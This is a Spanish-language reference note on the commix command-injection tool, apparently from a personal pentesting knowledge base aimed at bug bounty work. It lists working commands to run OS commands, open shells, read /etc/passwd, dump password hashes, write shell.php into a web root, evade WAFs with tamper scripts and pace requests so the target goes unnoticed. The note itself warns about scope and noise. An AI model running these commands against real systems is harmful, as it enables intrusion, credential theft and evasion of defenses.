---
tags:
  - Web/Red-Team
  - Command-Injection
  - Pentesting/Explotacion
  - Tipo/Arsenal
Descripción: "Los flags que de verdad se usan, cómo acotar el ruido con -p y --technique, y las tres opciones de evasión que deciden si pasa el filtro"
Fecha de actualización: 2026-12-27
Nota previa: "[[00 - Introducción a commix]]"
Nota siguiente: "[[02 - commix en bug bounty - OPSEC y criterio]]"
Area: "[[commix.base|commix]]"
---

La superficie de opciones de `commix` es grande. Esto es lo que se usa, agrupado por la decisión que resuelve cada flag.

# Entrada: cómo le das el objetivo

| Flag | Cuándo |
| - | - |
| `-u URL` | Un parámetro en la query string |
| `-d DATA` / `--data` | Cuerpo POST |
| **`-r REQUESTFILE`** | <mark style="background: #FFB86CA6;">La forma correcta para cualquier cosa no trivial</mark>: petición cruda guardada desde Burp |
| `--har=HAR` | Captura HAR del navegador |
| `-l LOGFILE` | Log de proxy o export HAR |
| `-x SITEMAP_URL` | Objetivos desde un `sitemap.xml` |
| `-m BULKFILE` | Lista de objetivos |
| `-s SESSION_FILE` | Reanudar desde un `.sqlite` guardado |

> [!important]+ `-r` resuelve el 80 % de los "no funciona"
> Guardas la petición desde Burp con su sesión, sus cabeceras y su cuerpo intactos, y te ahorras pelearte con el escapado de comillas en `-d`. <mark style="background: #8000E1A6;">Para una API con JSON anidado, cookies de sesión y un token CSRF, `-r peticion.txt` es la diferencia entre que funcione y que no</mark>, y además garantiza que estás atacando exactamente la petición que ya validaste a mano.

# Acotar: el flag que decide el ruido

```shell-session
$ commix -r req.txt -p ip --technique=T --batch
```

| Flag | Efecto |
| - | - |
| **`-p TEST_PARAMETER`** | <mark style="background: #FF5582A6;">Solo este parámetro</mark>. Si lo omites, prueba todos: cientos de peticiones |
| `--technique=rbtf` | Qué técnicas usar. Acotar a la que ya confirmaste a mano recorta el 75 % |
| `--level=1..3` | 1 por defecto; 2 añade cookies; 3 añade `Host`, `Referer` y `User-Agent` |
| `--skip-heuristics` | Salta la detección heurística previa |
| `--smart` | Solo prueba lo que parece prometedor |
| `--crawl=N` | Rastrea desde la URL (defecto 1) |

> [!danger]+ `--level=3` no es "más exhaustivo", es "más ruidoso"
> Cada nivel multiplica el número de puntos probados: nivel 3 inyecta en cabeceras que el WAF inspecciona con especial atención. <mark style="background: #FF5582A6;">Contra un objetivo con protección, `--level=3` sin acotar con `-p` es la receta para un baneo de IP</mark>, y un objetivo quemado no se recupera. Sube de nivel solo cuando el nivel 1 acotado no ha dado nada y tienes margen de peticiones.

# Ejecutar

```shell-session
$ commix -r req.txt -p ip --os-cmd="id"          # un comando, salir
$ commix -r req.txt -p ip --os-shell             # pseudo-terminal
$ commix -r req.txt -p ip --os-shell --pty       # promocionado a PTY completo
$ commix -r req.txt -p ip --web-root=/var/www/html --technique=F
```

| Flag | Qué hace |
| - | - |
| `--os-cmd=CMD` | Ejecuta un comando y termina — <mark style="background: #FFB86CA6;">lo correcto para una PoC</mark> |
| `--os-shell` | Pseudo-terminal interactivo |
| `--pty` | Promociona la shell a PTY completo |
| **`--web-root=DIR`** | El *document root*: <mark style="background: #FF5582A6;">requisito de la técnica `F`</mark> |
| `--url-reload` | Recarga la URL tras ejecutar, para apps que lo necesitan |
| `--proof` | Re-prueba el hallazgo: mata el falso positivo |

# Enumeración y ficheros

```shell-session
$ commix -r req.txt -p ip --current-user --hostname --is-root --sys-info
$ commix -r req.txt -p ip --file-read="/etc/passwd"
$ commix -r req.txt -p ip --file-write="shell.php" --file-dest="/var/www/html/s.php"
```

| Grupo | Flags |
| - | - |
| Identidad | `--current-user`, `--hostname`, `--is-root`, `--is-admin`, `--privileges` |
| Sistema | `--sys-info`, `--users`, `--passwords`, `--ps-version` |
| Ficheros | `--file-read`, `--file-write` + `--file-dest`, `--common-files` |
| Todo | `--all` — *"Retrieve everything"* |

> [!danger]+ `--all`, `--passwords` y `--file-write` no son para un engagement
> `--passwords` tira de los **hashes de contraseña** del sistema y `--all` lo intenta todo de golpe: en bug bounty eso es exfiltración masiva de credenciales, casi siempre fuera de alcance y motivo de cierre del reporte. `--file-write` **escribe en el servidor del cliente** — es un artefacto permanente con `mtime` y hash ([[13 - Telemetría y caza en Linux|telemetría]]). <mark style="background: #FF5582A6;">Para una PoC bastan `--os-cmd="id"` y `--hostname`</mark>, y nada de eso deja fichero.

# Evasión: los tres flags que deciden si pasa

```shell-session
$ commix -r req.txt -p ip --list-tampers
$ commix -r req.txt -p ip --tamper=space2ifs,randomcase
$ commix -r req.txt -p ip --skip-waf --random-agent
```

| Flag | Qué hace |
| - | - |
| **`--list-tampers`** | <mark style="background: #FFB86CA6;">La fuente de verdad del catálogo de tu instalación</mark> |
| `--tamper=A,B` | Aplica los scripts, en orden determinista. Encadenable |
| `--skip-waf` | Salta la **detección heurística** de WAF/IPS — no lo evade |
| `--random-agent` | `User-Agent` aleatorio |
| `--skip-urlencode`, `--skip-calc`, `--skip-subst` | Desactivan transformaciones que a veces rompen el `payload` |
| `--preprocess` / `--postprocess` | Scripts propios sobre la petición y la respuesta |

> [!warning]+ No te fíes de ninguna lista de tampers publicada, ni de esta
> La release **v4.2 "Talos"** renombró, cambió y eliminó opciones de la CLI, y las listas de nombres de tamper que circulan en cheatsheets son anteriores. <mark style="background: #FF5582A6;">La única lista válida es la de tu binario: `commix --list-tampers`</mark>. Los que la wiki documenta a día de hoy incluyen `space2ifs`, `randomcase`, `dashlesstest`, `phphexname`, `phpconcat`, `phpserverheaders`, `pyhexname`, `phpregreplace`, `jsvmescape` y `nashornexec` — y esa enumeración no pretende ser completa.
>
> Y el matiz de `--skip-waf`: **no evade nada**. Solo le dice a commix que no pierda peticiones comprobando si hay un WAF. Si quieres evadir, eso es `--tamper`.

# Red y ritmo

| Flag | Defecto | Nota |
| - | - | - |
| `--timeout` | 30 s | |
| `--retries` | 3 | Reintenta en 502/503/504, **no** en 500 |
| `--delay` | — | Acepta fracciones (`0.4`) |
| `--jitter` | — | Variación aleatoria del retardo |
| `--threads` | 1 (máx. **10**) | <mark style="background: #FFB86CA6;">Lo que acelera la extracción ciega</mark> |
| `--proxy` | — | `(http\|https\|socks4\|socks5)://host:puerto` |
| `--tor` | — | Red Tor |
| `--batch` | — | Sin preguntas interactivas |

commix además **se autolimita** al recibir respuestas de *rate limit* (429).

> [!success]+ La combinación que usa un profesional
> ```shell-session
> $ commix -r req.txt -p ip --technique=T --threads=5 --delay=0.5 --jitter \
>          --proxy=http://127.0.0.1:8080 --batch --proof --os-cmd="id"
> ```
> <mark style="background: #8000E1A6;">`-p` acotado, la técnica que ya confirmaste, `--proof` para no reportar un falso positivo, `--proxy` por Burp para ver y reutilizar el `payload`, y `--os-cmd` en vez de `--os-shell` para no abrir una sesión interactiva que no necesitas</mark>. Por debajo del `--delay` y el `--jitter`, el objetivo no nota una ráfaga.

# Sesión y artefactos

```text
.output/
└── logs.txt        # log de la ejecución, en el directorio de trabajo
```

`--ignore-session` ignora lo almacenado, `--flush-session` lo borra para el objetivo actual, y `--output-dir` cambia la ruta. `--report-json` y `--results-file` producen los informes.

Cómo elegir entre commix y el trabajo manual, y qué no hacer en un programa real: [[02 - commix en bug bounty - OPSEC y criterio]].

> [!info]+ Fuentes
> Flags y textos de ayuda verificados contra la [wiki oficial de uso](https://github.com/commixproject/commix/wiki/Usage) y [`src/utils/settings.py`](https://github.com/commixproject/commix/blob/master/src/utils/settings.py); cambios incompatibles de v4.2 en las [notas de la release](https://api.github.com/repos/commixproject/commix/releases/latest). Consultado 2026-12-27.
